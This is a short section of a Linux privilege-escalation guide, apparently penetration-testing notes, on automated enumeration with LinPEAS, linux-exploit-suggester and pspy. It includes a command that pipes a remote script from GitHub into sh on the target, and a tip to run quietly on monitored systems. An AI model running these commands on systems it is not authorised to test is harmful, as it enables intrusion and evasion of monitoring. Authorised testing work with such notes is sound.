# Automated Enumeration

Before manual inspection, run automated tools to surface the broadest set of findings. Pipe output to a file for offline review and cross-referencing.

```bash
# LinPEAS -- transfer and execute
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh | tee /dev/shm/linpeas.out

# Minimal execution to reduce noise on monitored systems
./linpeas.sh -s -q 2>/dev/null | tee /dev/shm/linpeas_quiet.out

# Kernel exploit suggestion
./linux-exploit-suggester.sh --uname "$(uname -r)"

# pspy -- monitor processes without root (watches procfs)
./pspy64 -pf -i 1000 | tee /dev/shm/pspy.out
```

Review LinPEAS output section by section. Focus on red and yellow highlights. Cross-reference SUID findings with GTFOBins immediately.

---
